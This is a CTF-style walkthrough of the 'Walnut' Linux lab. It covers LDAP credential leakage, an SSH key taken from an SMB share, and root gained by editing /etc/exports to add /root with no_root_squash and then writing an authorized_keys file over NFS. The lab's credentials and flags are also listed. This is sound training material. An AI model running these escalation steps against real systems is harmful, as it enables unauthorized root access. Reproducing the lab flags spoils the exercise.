+++
title = "Walnut - Walkthrough"
date = "2026-12-12"
author = "nvru"
description = "Walkthrough for the Walnut lab (Medium Linux)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "smb",
  "nfs",
  "ldap",
  "openldap",
  "ssh",
  "no-root-squash",
  "privilege-escalation",
  "medium"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Linux (Ubuntu)
- **Difficulty:** `Medium`
- **Attacker IP:** `10.200.89.39`
- **Target IP:** `10.1.114.35`
- **Hostname:** `walnut.local`
- **Initial Credentials:** `larryburns:IloveMontgommery!`

You have been assigned a penetration test on a critical Linux server in the client's environment. The objective is to gain root-level access and demonstrate maximum impact.

The client provided credentials for an **Assumed Breach** scenario.

> The credentials are not wrong. The box is working as intended... Try Harder ;)

---

## Enumeration

### Port Scanning

```bash
rustscan -a 10.1.114.35 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

```text
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
111/tcp   open  rpcbind     2-4 (RPC #100000)
139/tcp   open  netbios-ssn Samba smbd 4
389/tcp   open  ldap        OpenLDAP 2.2.X - 2.3.X
445/tcp   open  netbios-ssn Samba smbd 4
2049/tcp  open  nfs_acl     3 (RPC #100227)
39329/tcp open  mountd      1-3 (RPC #100005)
46117/tcp open  nlockmgr    1-4 (RPC #100021)
52695/tcp open  mountd      1-3 (RPC #100005)
53077/tcp open  mountd      1-3 (RPC #100005)
57691/tcp open  status      1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The scan exposed a Linux host running SMB, LDAP, and NFS:

| Port              | Service  | Notes                |
| ----------------- | -------- | -------------------- |
| 22                | SSH      | OpenSSH 9.6p1 Ubuntu |
| 111               | rpcbind  | RPC port mapper      |
| 139/445           | SMB      | Samba smbd 4         |
| 389               | LDAP     | OpenLDAP             |
| 2049              | NFS      | Network File System  |
| 39329/52695/53077 | mountd   | NFS mount daemon     |
| 46117             | nlockmgr | NFS lock manager     |

### Hosts Entry

I generated a hosts entry with NetExec.

```bash
nxc smb 10.1.114.35 --generate-hosts-file /etc/hosts
```

![Generate hosts file](/images/hsm/walnut/02.png)

NetExec added the entry in uppercase, so I also made sure the lowercase hostname resolved.

### SSH

I first tried SSH with the provided credentials, but password authentication did not work for `larryburns`.

```bash
ssh 10.1.114.35 -l larryburns
```

![SSH as larryburns failed](/images/hsm/walnut/01.png)

### SMB

I validated the credentials against SMB.

```bash
nxc smb 10.1.114.35 -u 'larryburns' -p 'IloveMontgommery!' --shares
```

The credentials were valid, but no shares were available. NetExec treated `larryburns` as a guest account, so the resulting guest permissions were not useful.

![SMB shares as larryburns](/images/hsm/walnut/04.png)

I repeated the check using the hostname.

```bash
nxc smb walnut.local -u larryburns -p 'IloveMontgommery!' --shares
```

The result was the same.

![SMB shares via hostname](/images/hsm/walnut/05.png)

### NFS

I enumerated NFS exports.

```bash
nxc nfs walnut.local --enum-shares
```

NFS enumeration also returned nothing useful.

![NFS shares](/images/hsm/walnut/03.png)

### LDAP

I checked LDAP authentication.

```bash
nxc ldap walnut.local -u larryburns -p 'IloveMontgommery!'
```

![LDAP authentication](/images/hsm/walnut/06.png)

This was OpenLDAP rather than Active Directory, so I queried it directly.

```bash
ldapsearch -x -H ldap://walnut.local \
  -D "uid=larryburns,ou=people,dc=walnut,dc=local" \
  -w 'IloveMontgommery!' \
  -b "dc=walnut,dc=local"
```

The output exposed credentials for the `automation` user.

![LDAP search results](/images/hsm/walnut/07.png)

---

## Foothold as automation

I validated the discovered credentials over SMB.

```bash
nxc smb walnut.local -u automation -p 'asdh023incasdahff9' --shares
```

![automation SMB access](/images/hsm/walnut/08.png)

SSH with the password did not work because the account required a public key.

![automation SSH requires key](/images/hsm/walnut/09.png)

### Automation Share

The `automation` account had access to the `automation` share.

```bash
smbclient "//walnut.local/automation" -U 'automation%asdh023incasdahff9'
```

![automation share](/images/hsm/walnut/10.png)

![automation share contents](/images/hsm/walnut/11.png)

The share contained a home directory layout.

![automation home files](/images/hsm/walnut/12.png)

Inside `.ssh` was a private key.

![automation private key](/images/hsm/walnut/13.png)

### SSH as automation

I downloaded the key and used it to authenticate.

```bash
ssh 10.1.114.35 -l automation -i id_rsa
```

![SSH as automation](/images/hsm/walnut/14.png)

I checked sudo permissions, but `automation` had none.

```bash
sudo -l
```

![sudo permissions for automation](/images/hsm/walnut/15.png)

There was also no `doas` access.

![doas check](/images/hsm/walnut/16.png)

---

## Privilege Escalation

### Local Job Accounts

Inside `automation`'s home directory was a `.hidden` directory containing four files.

![.hidden directory](/images/hsm/walnut/17.png)

The files looked like they could contain credentials.

![.hidden file contents](/images/hsm/walnut/18.png)

I checked `/etc/passwd` and found four additional users: `localjob1` through `localjob4`.

![localjob users](/images/hsm/walnut/19.png)

Before checking the individual accounts, I reviewed the scripts and logs in the home directory.

![Automation scripts](/images/hsm/walnut/20.png)

![Automation logs](/images/hsm/walnut/21.png)

The `.hidden` filenames matched MD5 hashes of the usernames.

```bash
for i in {1..4}; do
  h=$(echo -n "localjob$i" | md5sum | cut -d' ' -f1)
  echo "===================="
  echo "User: localjob$i"
  echo "Hash: $h"
  for f in .hidden/"$h"*; do
    [ -f "$f" ] && {
      echo "Found file: $f"
      echo "Content:"
      cat "$f"
    }
  done
done
```

![Extracted localjob credentials](/images/hsm/walnut/22.png)

```text
localjob1:brYfZknjTirtrPgM8V65
localjob2:cKvFZVPbrxEqCkCLPM70
localjob3:vyZzRcreRGDjbq9t19Tb
localjob4:Q8NPUgCvuBQ636tzFBh3
```

### localjob1 / localjob2

`localjob1` had no sudo permissions.

![localjob1 sudo check](/images/hsm/walnut/23.png)

There was nothing useful in the account.

![localjob1 enumeration](/images/hsm/walnut/24.png)

`localjob2` was also a dead end.

![localjob2 enumeration](/images/hsm/walnut/25.png)

![localjob2 checks](/images/hsm/walnut/26.png)

### localjob3

`localjob3` had an empty bash history.

![localjob3 history](/images/hsm/walnut/27.png)

However, `localjob3` could restart the NFS service without a password.

![localjob3 sudo permissions](/images/hsm/walnut/28.png)

`/etc/exports` also had extended permissions.

![exports permissions](/images/hsm/walnut/29.png)

I checked the ACLs.

```bash
getfacl /etc/exports
```

![getfacl exports](/images/hsm/walnut/30.png)

`localjob3` could read and write the file. I added `/root` as an NFS export with `rw`, `sync`, and `no_root_squash`.

![Edit exports](/images/hsm/walnut/31.png)

I restarted NFS and re-enumerated the shares.

```bash
sudo /usr/bin/systemctl restart nfs-kernel-server.service
nxc nfs walnut.local --enum-shares
```

![NFS exports after change](/images/hsm/walnut/32.png)

![Root NFS export](/images/hsm/walnut/33.png)

![Root NFS export confirmation](/images/hsm/walnut/34.png)

### Root via NFS

I generated a new SSH key.

```bash
ssh-keygen -q -N '' -f walnut
```

![Generate root SSH key](/images/hsm/walnut/35.png)

Using NetExec, I uploaded the public key directly to root's `authorized_keys`.

```bash
nxc nfs walnut.local --put-file walnut.pub /root/.ssh/authorized_keys
```

Alternatively, I could mount the exported `/root` directory and write the key manually.

```bash
mkdir -p /tmp/walnut-root
sudo mount -t nfs walnut.local:/root /tmp/walnut-root
sudo mkdir -p /tmp/walnut-root/.ssh
sudo cp walnut.pub /tmp/walnut-root/.ssh/authorized_keys
sudo chmod 700 /tmp/walnut-root/.ssh
sudo chmod 600 /tmp/walnut-root/.ssh/authorized_keys
```

Either method allowed me to authenticate as root.

```bash
ssh root@walnut.local -i walnut
```

![Root access via NFS](/images/hsm/walnut/36.png)

`localjob4` had no sudo permissions or useful group memberships.

![localjob4 sudo check](/images/hsm/walnut/37.png)

![localjob4 groups](/images/hsm/walnut/38.png)

### Cleanup

I removed the `/root` export from `/etc/exports`.

![Remove root export](/images/hsm/walnut/39.png)

Then I restarted NFS again.

```bash
sudo /usr/bin/systemctl restart nfs-kernel-server.service
```

![Restart NFS](/images/hsm/walnut/40.png)

---

## Tools

```bash
cargo install rustscan
pipx install netexec
```

| Tool         | Install / Reference                         |
| ------------ | ------------------------------------------- |
| `smbclient`  | System package (Samba); `man smbclient`     |
| `ldapsearch` | System package (OpenLDAP); `man ldapsearch` |
| `nfs-common` | System package; `man mount.nfs`             |

---

## Credentials

```text
larryburns:IloveMontgommery!     # initial SMB / LDAP
automation:asdh023incasdahff9    # LDAP / SMB
localjob1:brYfZknjTirtrPgM8V65
localjob2:cKvFZVPbrxEqCkCLPM70
localjob3:vyZzRcreRGDjbq9t19Tb
localjob4:Q8NPUgCvuBQ636tzFBh3
root:SSH key (walnut)            # written through NFS no_root_squash
```

## Flags

```text
user:c3dcdda3950b1eca68477ce65da82392
root:f42a447b64f431b99d7fe59f65f71bc7
```

---

## Summary

The initial credentials worked over SMB and LDAP but did not provide SSH access. LDAP enumeration exposed the `automation` account, whose SMB home directory contained an SSH private key. After authenticating as `automation`, a hidden directory revealed credentials for four `localjob` users. `localjob3` could restart NFS and had write access to `/etc/exports`, so I added `/root` as an export with `no_root_squash`, restarted NFS, and wrote an SSH key into root's `authorized_keys`. That provided root access and completed the challenge.
